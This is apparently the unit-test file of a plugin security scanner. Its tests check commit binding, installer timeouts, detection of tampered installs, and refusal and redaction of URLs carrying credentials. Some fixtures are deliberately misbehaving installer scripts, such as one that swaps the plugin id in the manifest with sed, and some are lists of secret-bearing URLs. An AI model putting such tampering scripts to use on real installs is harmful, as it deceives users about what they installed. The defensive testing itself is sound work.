        shown_commit, shown_token = first["head"], first["token"]
        self.commit("two")
        second = scanner.do_scan(self.repo)
        self.assertNotEqual(second["head"], shown_commit)
        # What the older panel still shows: the first commit and the first scan.
        self.refused("scan-replaced", first["id"], shown_commit, True, shown_token)
        self.refused("not-scanned", first["id"], shown_commit, True)  # even without the token
        self.refused("scan-replaced", first["id"], second["head"], True, shown_token)

    def test_an_install_names_the_commit_it_gets(self):
        first = scanner.do_scan(self.repo)
        self.commit("two")
        second = scanner.do_scan(self.repo)
        result = scanner.do_install(second["id"], second["head"], True, second["token"], **EXPECT)
        self.assertEqual(result["commit"], second["head"])
        self.assertTrue(self.installed())
        with open(os.path.join(result["path"], "notes.txt")) as handle:
            self.assertEqual(handle.read(), "two")

    def test_a_short_or_odd_commit_is_refused(self):
        result = scanner.do_scan(self.repo)
        self.refused("invalid-sha", result["id"], result["head"][:10], True, result["token"])
        self.refused("invalid-sha", result["id"], "--oops", True, result["token"])

    def test_a_rescan_while_the_question_is_open_cancels_the_install(self):
        shown = scanner.do_scan(self.repo)

        class Terminal(io.StringIO):
            def isatty(self):
                return True

        def answer(prompt):
            self.commit("two")
            scanner.do_scan(self.repo)  # somebody scans the same repository meanwhile
            return "yes"

        with mock.patch.object(sys, "stdin", Terminal()), mock.patch.object(sys, "stdout", Terminal()), \
                mock.patch("builtins.input", answer):
            self.refused("scan-replaced", shown["id"], shown["head"], False, shown["token"])

    def test_a_scan_waits_for_an_install_and_says_when_it_is_busy(self):
        result = scanner.do_scan(self.repo)
        lock_path = os.path.join(self.tmp.name, "state", "plugin-guard", "locks", result["id"] + ".lock")
        with open(lock_path, "w") as handle:
            fcntl.flock(handle, fcntl.LOCK_EX)
            started = time.monotonic()
            with mock.patch.object(scanner, "LOCK_WAIT", 1):
                with self.assertRaises(scanner.GuardError) as caught:
                    scanner.do_scan(self.repo)
                self.assertEqual(caught.exception.code, "busy")
                with self.assertRaises(scanner.GuardError) as caught:
                    scanner.do_install(result["id"], result["head"], True, result["token"], **EXPECT)
                self.assertEqual(caught.exception.code, "busy")
            self.assertLess(time.monotonic() - started, 6)
        scanner.do_scan(self.repo)  # free again

    def test_a_stalled_installer_is_stopped_on_time_with_everything_it_started(self):
        marker = os.path.join(self.tmp.name, "alive")
        self.adder(f"#!/bin/sh\n(sleep 3; touch {marker}) &\nsleep 30\n")
        result = scanner.do_scan(self.repo)
        started = time.monotonic()
        with mock.patch.object(scanner, "GIT_TIMEOUT", 2):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.do_install(result["id"], result["head"], True, result["token"], **EXPECT)
        self.assertEqual(caught.exception.code, "timeout")
        self.assertLess(time.monotonic() - started, 12)
        time.sleep(4)
        self.assertFalse(os.path.exists(marker), "a process the installer started outlived the kill")

    def test_a_failing_installer_is_reported(self):
        self.adder("#!/bin/sh\necho nope >&2\nexit 3\n")
        result = scanner.do_scan(self.repo)
        self.refused("install-failed", result["id"], result["head"], True, result["token"])


    # ---- the plugin the person is shown is the plugin of the commit installed

    def manifest(self, plugin_id, version="1.0.0", **extra):
        with open(os.path.join(self.repo, "manifest.json"), "w") as handle:
            json.dump({"schemaVersion": 1, "id": plugin_id, "name": plugin_id, "version": version, **extra}, handle)
        return self.commit(f"{plugin_id} {version}")

    def two_plugins(self):
        """The verified commit is fixture.bound 1.0.0, HEAD is fixture.other 2.0.0."""
        verified = self.git("rev-parse", "HEAD")
        self.manifest("fixture.other", "2.0.0")
        return verified, scanner.do_scan(self.repo, verified)

    def present(self, plugin_id):
        return os.path.lexists(os.path.join(self.tmp.name, "config", "omarchy", "plugins", plugin_id))

    def test_the_scan_says_who_each_commit_is(self):
        verified, result = self.two_plugins()
        self.assertEqual(result["headPlugin"], {"id": "fixture.other", "name": "fixture.other", "version": "2.0.0"})
        self.assertEqual(result["verifiedPlugin"], {"id": "fixture.bound", "name": "Bound", "version": "1.0.0"})
        self.assertEqual(result["verifiedPluginProblem"], "")

    def test_the_verified_commit_installs_the_plugin_it_declares(self):
        verified, result = self.two_plugins()
        done = scanner.do_install(result["id"], verified, True, result["token"], expect_id="fixture.bound", expect_version="1.0.0")
        self.assertEqual(done["pluginId"], "fixture.bound")
        self.assertTrue(self.present("fixture.bound"))
        self.assertFalse(self.present("fixture.other"))

    def test_a_commit_that_holds_another_plugin_than_the_one_shown_is_refused(self):
        verified, result = self.two_plugins()
        # The verified commit, but the question named HEAD's plugin (the bug the review found).
        self.refused("plugin-changed", result["id"], verified, True, result["token"], expect_id="fixture.other", expect_version="2.0.0")
        # HEAD, but the question named the verified commit's plugin.
        self.refused("plugin-changed", result["id"], result["head"], True, result["token"], expect_id="fixture.bound", expect_version="1.0.0")
        # The right plugin, the wrong version.
        self.refused("plugin-changed", result["id"], verified, True, result["token"], expect_id="fixture.bound", expect_version="9.9.9")
        self.assertFalse(self.present("fixture.bound") or self.present("fixture.other"))
        self.assertFalse(os.path.exists(os.path.join(os.environ["PLUGIN_GUARD_TMP"], result["id"], "install")))

    def test_a_bound_install_must_say_which_plugin_it_expects(self):
        result = scanner.do_scan(self.repo)
        self.refused("invalid-request", result["id"], result["head"], True, result["token"], expect_id=None, expect_version=None)

    def test_a_verified_commit_without_a_readable_manifest_is_unknown_not_guessed(self):
        os.remove(os.path.join(self.repo, "manifest.json"))
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "no manifest")
        no_manifest = self.git("rev-parse", "HEAD")
        self.manifest("fixture.bound")
        result = scanner.do_scan(self.repo, no_manifest)
        self.assertEqual(result["verifiedPlugin"], {})
        self.assertTrue(result["verifiedPluginProblem"])
        self.assertEqual(result["headPlugin"]["id"], "fixture.bound")

    def test_an_oversized_manifest_is_cut_not_read_whole(self):
        self.manifest("fixture.bound", description="x" * (scanner.MAX_MANIFEST_BYTES * 2))
        big = self.git("rev-parse", "HEAD")
        self.manifest("fixture.bound", "2.0.0")
        result = scanner.do_scan(self.repo, big)
        self.assertEqual(result["verifiedPlugin"], {})
        self.assertIn("too large", result["verifiedPluginProblem"])

    def test_what_was_installed_is_checked_against_what_was_checked(self):
        result = scanner.do_scan(self.repo)
        # An installer that leaves another plugin id in the folder.
        self.adder("""#!/bin/sh
mkdir -p "$XDG_CONFIG_HOME/omarchy/plugins" && cp -a "$1" "$XDG_CONFIG_HOME/omarchy/plugins/fixture.bound"
sed -i 's/fixture.bound/fixture.swapped/' "$XDG_CONFIG_HOME/omarchy/plugins/fixture.bound/manifest.json"
""")
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.do_install(result["id"], result["head"], True, result["token"], **EXPECT)
        self.assertEqual(caught.exception.code, "install-mismatch")
        self.assertIn("fixture.swapped", caught.exception.message)
        # An installer that leaves the folder at another commit.
        shutil.rmtree(os.path.join(self.tmp.name, "config", "omarchy", "plugins", "fixture.bound"))
        self.adder("""#!/bin/sh
mkdir -p "$XDG_CONFIG_HOME/omarchy/plugins" && cp -a "$1" "$XDG_CONFIG_HOME/omarchy/plugins/fixture.bound"
git -C "$XDG_CONFIG_HOME/omarchy/plugins/fixture.bound" -c user.name=t -c user.email=t@t commit -q --allow-empty -m other
""")
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.do_install(result["id"], result["head"], True, result["token"], **EXPECT)
        self.assertEqual(caught.exception.code, "install-mismatch")
        self.assertIn("different commit", caught.exception.message)

    def test_a_correct_install_passes_the_check_of_the_installed_copy(self):
        result = scanner.do_scan(self.repo)
        done = scanner.do_install(result["id"], result["head"], True, result["token"], **EXPECT)
        self.assertEqual(done["commit"], result["head"])
        self.assertTrue(self.present("fixture.bound"))


class UrlCredentials(unittest.TestCase):
    """The 0.1.6 review: a URL with a user name, password or token must never reach git or a saved record."""

    def test_rejects_credentials_in_every_form(self):
        for bad in ("https://tok@github.com/a/b", "https://user:pass@github.com/a/b", "http://u:p@h/a", "git://u@h/a",
                    "ssh://git:secret@h/a", "ssh://a@b@h/a", "file://u@h/a", "https://github.com/a/b?token=abc", "https://github.com/a/b#frag"):
            with self.assertRaises(scanner.GuardError, msg=bad) as caught:
                scanner.validate_url(bad)
            self.assertNotIn(bad, caught.exception.message)  # the refusal never echoes the URL

    def test_a_bare_ssh_user_is_not_a_credential(self):
        for good in ("ssh://git@github.com/a/b", "git@github.com:a/b.git"):
            scanner.validate_url(good)

    def test_nothing_is_run_and_nothing_saved_for_a_url_with_credentials(self):
        state = tempfile.mkdtemp()
        with mock.patch.dict(os.environ, {"XDG_STATE_HOME": state, "XDG_CACHE_HOME": state}), mock.patch.object(scanner, "git") as git:
            with self.assertRaises(scanner.GuardError):
                scanner.do_scan("https://user:hunter2@example.invalid/a/b.git")
            git.assert_not_called()
        for base, _, names in os.walk(state):
            for name in names:
                with open(os.path.join(base, name), errors="replace") as handle:
                    self.assertNotIn("hunter2", handle.read())
        shutil.rmtree(state)

    def test_redaction_cuts_credentials_query_and_fragment(self):
        self.assertEqual(scanner.redact_url("https://u:hunter2@h/a/b.git?t=1#x"), "https://h/a/b.git")
        self.assertEqual(scanner.redact_url("git@github.com:a/b.git"), "git@github.com:a/b.git")


class UrlOnStdin(unittest.TestCase):
    """The 0.1.7 review: the panel handed the URL to Python as an argument, readable by every local
    process before the scanner looked at it. The URL now arrives on standard input."""

    SECRET = "hunter2"

    def run_main(self, argv, stdin_text, state):
        out, err = io.StringIO(), io.StringIO()
        with mock.patch.dict(os.environ, {"XDG_STATE_HOME": state, "XDG_CACHE_HOME": state}), \
                mock.patch.object(sys, "stdin", io.StringIO(stdin_text)), \
                mock.patch.object(scanner.select, "select", lambda r, w, x, t=None: (r, [], [])), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = scanner.main(argv)
        return code, out.getvalue(), err.getvalue()

    def test_the_url_is_read_from_stdin_and_scanned(self):
        state = tempfile.mkdtemp()
        with mock.patch.object(scanner, "do_scan", return_value={"ok": True, "verdict": "safe"}) as do_scan:
            self.run_main(["scan", "--url-stdin", "--json", "--no-save"], "https://github.com/a/b.git\n", state)
        do_scan.assert_called_once_with("https://github.com/a/b.git", "")
        shutil.rmtree(state)

    def test_no_form_of_credentials_survives_anywhere(self):
        # Every shape of a URL that carries a secret, over stdin: refused, never echoed, never saved,
        # and no git command is run.
        bad = [f"https://user:{self.SECRET}@h/a/b", f"https://{self.SECRET}@h/a/b", f"ssh://git:{self.SECRET}@h/a/b",
               f"https://h/a/b?token={self.SECRET}", f"https://h/a/b#{self.SECRET}", f"git://{self.SECRET}@h/a",
               f"https://us%40er:{self.SECRET}@h/a", f"HTTPS://u:{self.SECRET}@h/a", f"https://h/a b?t={self.SECRET}",
               f"https://u:{self.SECRET}@h/a\tb", f"file://u:{self.SECRET}@h/a", f"ssh://a@b:{self.SECRET}@h/a"]
        for url in bad:
            state = tempfile.mkdtemp()
            with mock.patch.object(scanner, "git") as git:
                code, out, err = self.run_main(["scan", "--url-stdin", "--json"], url + "\n", state)
                git.assert_not_called()
            self.assertEqual(code, 2, msg=url)
            self.assertNotIn(self.SECRET, out + err, msg=url)
            for base, _, names in os.walk(state):
                for name in names:
                    with open(os.path.join(base, name), errors="replace") as handle:
                        self.assertNotIn(self.SECRET, handle.read(), msg=f"{url} -> {name}")
            shutil.rmtree(state)

    def test_an_url_in_both_places_is_refused_without_echo(self):
        state = tempfile.mkdtemp()
        code, out, err = self.run_main(["scan", "--url-stdin", "--json", "--no-save", f"https://u:{self.SECRET}@h/a"], "https://h/a\n", state)
        self.assertEqual(code, 2)
        self.assertNotIn(self.SECRET, out + err)
        shutil.rmtree(state)

    def test_only_the_first_line_is_used(self):
        state = tempfile.mkdtemp()
        with mock.patch.object(scanner, "do_scan", return_value={"ok": True, "verdict": "safe"}) as do_scan:
            self.run_main(["scan", "--url-stdin", "--json", "--no-save"], "https://h/a\nhttps://u:%s@h/b\n" % self.SECRET, state)
        do_scan.assert_called_once_with("https://h/a", "")
        shutil.rmtree(state)

    def test_nothing_on_stdin_is_an_error_not_a_hang(self):
        state = tempfile.mkdtemp()
        out = io.StringIO()
        with mock.patch.dict(os.environ, {"XDG_STATE_HOME": state}), mock.patch.object(scanner.select, "select", lambda r, w, x, t=None: ([], [], [])), \
                contextlib.redirect_stdout(out):
            code = scanner.main(["scan", "--url-stdin", "--json", "--no-save"])
        self.assertEqual(code, 2)
        self.assertIn("invalid-url", out.getvalue())
        shutil.rmtree(state)

    def test_a_real_process_takes_the_url_from_stdin_only(self):
        # The process the panel starts: its command line must not hold the URL, and a refused URL is not echoed.
        state = tempfile.mkdtemp()
        env = dict(os.environ, XDG_STATE_HOME=state, XDG_CACHE_HOME=state)
        done = subprocess.run([sys.executable, "-I", os.path.join(HERE, "..", "scanner.py"), "scan", "--json", "--url-stdin"],
                              input=f"https://u:{self.SECRET}@h/a\n", capture_output=True, text=True, env=env, timeout=30)
        self.assertEqual(done.returncode, 2)
        self.assertNotIn(self.SECRET, done.stdout + done.stderr)
        self.assertIn("credentials", json.loads(done.stdout)["error"]["message"])
        shutil.rmtree(state)


class IncompleteScan(unittest.TestCase):
    """The 0.1.6 review: code that was skipped or cut is never a Safe verdict."""

    def make(self):
        root = tempfile.mkdtemp()
        with open(os.path.join(root, "manifest.json"), "w") as handle:
            json.dump({"schemaVersion": 1, "id": "fixture.incomplete", "name": "x", "version": "1", "kinds": ["widget"],
                       "entryPoints": {"widget": "Main.qml"}}, handle)
        with open(os.path.join(root, "Main.qml"), "w") as handle:
            handle.write("import QtQuick\nItem {}\n")
        self.addCleanup(shutil.rmtree, root, True)
        return root

    def test_the_baseline_is_safe(self):
        self.assertEqual(scanner.scan_tree(self.make())["verdict"], "safe")

    def test_a_file_cut_at_the_size_limit_is_not_safe(self):
        root = self.make()
        with open(os.path.join(root, "big.js"), "w") as handle:
            handle.write("// x\n" * (scanner.MAX_FILE_BYTES // 5) + "// end\n")
        result = scanner.scan_tree(root)
        self.assertNotEqual(result["verdict"], "safe")
        self.assertIn("incomplete", rules(result, "medium"))

    def test_an_unreadable_file_is_not_safe(self):
        root = self.make()
        path = os.path.join(root, "hidden.js")
        with open(path, "w") as handle:
            handle.write("Qt.quit()\n")
        os.chmod(path, 0)
        if os.access(path, os.R_OK):
            self.skipTest("running as a user that can read everything")
        result = scanner.scan_tree(root)
        self.assertNotEqual(result["verdict"], "safe")
        self.assertIn("incomplete", rules(result, "medium"))

    def test_an_unlistable_folder_is_not_safe(self):
        root = self.make()
        folder = os.path.join(root, "sub")
        os.mkdir(folder)
        with open(os.path.join(folder, "a.js"), "w") as handle:
            handle.write("x\n")
        os.chmod(folder, 0)
        self.addCleanup(os.chmod, folder, 0o700)
        if os.access(folder, os.R_OK):
            self.skipTest("running as a user that can read everything")
        result = scanner.scan_tree(root)
        self.assertNotEqual(result["verdict"], "safe")
        self.assertIn("incomplete", rules(result, "medium"))

    def test_a_fifo_is_not_safe(self):
        root = self.make()
        os.mkfifo(os.path.join(root, "pipe.js"))
        result = scanner.scan_tree(root)
        self.assertNotEqual(result["verdict"], "safe")
        self.assertIn("incomplete", rules(result, "medium"))


class ShownAgainstInstalled(unittest.TestCase):
    """The 0.1.6 review: nothing may call a typed-in commit verified or apply HEAD's verdict to it."""

    def test_no_text_claims_the_commit_was_verified(self):
        with open(os.path.join(HERE, "..", "i18n", "en.json")) as handle:
            strings = json.load(handle)
        for key in ("install.verified", "install.verifiedNotScanned", "install.verifiedUnknown"):
            self.assertNotIn("marketplace verified", strings[key], key)
        self.assertIn("not scanned", strings["install.verifiedNotScanned"].lower())


if __name__ == "__main__":
    unittest.main(verbosity=1)
